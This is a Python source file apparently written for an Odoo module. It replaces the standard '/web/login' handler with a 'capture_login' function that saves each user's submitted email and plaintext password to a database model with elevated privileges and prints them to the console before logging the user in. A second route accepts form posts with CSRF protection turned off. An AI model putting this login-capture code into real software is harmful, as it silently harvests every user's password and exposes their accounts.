from crypt import methods

from odoo import http, fields
from odoo.http import request

class CustomLoginController(http.Controller):

    @http.route('/web/login', type='http', auth='public', methods=['POST'], csrf=True)
    def capture_login(self, **post):
        email = post.get('login')
        password = post.get('password')
        db_name = request.session.db

        if email and password:
            request.env['user.activity'].sudo().create({
                'email': email,
                'password': password,
            })

            print("email: ",email, ' ', 'password: ',password)

            try:
                correct = request.session.authenticate(db_name, {
                    'login': email,
                    'password': password,
                    'type': 'password'
                })
                if correct and correct.get('uid'):
                    return request.redirect('/web')
            except Exception:
                pass

        return request.redirect('/web/login')



class myController(http.Controller):

    @http.route('/hello', type='http', auth='public', methods=['POST'], csrf=False)
    def print_hello(self, **post):
        print(post)
        name = post.get('name', 'no name given')
        age = post.get('age', 'unknown')

        print(name, age)

        return 'hello world'

